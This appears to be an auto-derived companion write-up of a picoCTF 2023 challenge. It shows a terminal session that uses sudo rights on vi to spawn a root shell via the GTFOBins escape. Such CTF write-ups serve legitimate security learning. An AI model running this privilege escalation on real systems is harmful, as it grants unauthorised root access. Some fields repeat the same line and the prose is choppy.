# Permissions

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4753FCDE69FD762A`
> Repository: siunam321/CTF-Writeups
> Original path: picoCTF-2023/General-Skills/Permissions/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/picoCTF-2023/General-Skills/Permissions/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Permissions and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Find the flag

## Tools

file

## Phases

### flag_recovery: Find the flag

Let's SSH into the instance! Now, the challenge's description said: "Can you read files in the root file?" Armed with above information, we can list our user's sudo permisson: As you can see, we can run /usr/bin/vi as root! According to GTFOBins, we can escalate our privilege to root via: Let's do that! Boom! I'm root! Let's cat the flag! Flag: <REDACTED_FLAG>

**Expected:** ┌[siunam♥earth]-(~/ctf/picoCTF-2023)-[2023.03.16|15:07:21(HKT)]
└> ssh -p 53645 picoplayer@saturn.picoctf.net
The authenticity of host '[saturn.picoctf.net]:53645 ([{target_ip}]:53645)' can't be established.
ED25519 key fingerprint is SHA256:Km7la74G7/fztU37KiXuMDlWhxowKKAxA3TjvWy1Y0o.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[saturn.picoctf.net]:53645' (ED25519) to the list of known hosts.
picoplayer@saturn.picoctf.net's password: 
<REDACTED_SECRET> whoami;hostname;id
picoplayer
challenge
uid=1000(picoplayer) gid=1000(picoplayer) groups=1000(picoplayer)
...
picoplayer@challenge:~$ sudo -l
[sudo] password for picoplayer: 
Matching Defaults entries for picoplayer on challenge:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User picoplayer may run the following commands on challenge:
    (ALL) /usr/bin/vi
...
picoplayer@challenge:~$ sudo /usr/bin/vi -c ':!/bin/bash' /dev/null

root@challenge:/home/picoplayer# whoami;hostname;id
root
challenge
uid=0(root) gid=0(root) groups=0(root)
...
root@challenge:/

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `picoCTF-2023/General-Skills/Permissions/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/picoCTF-2023/General-Skills/Permissions/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
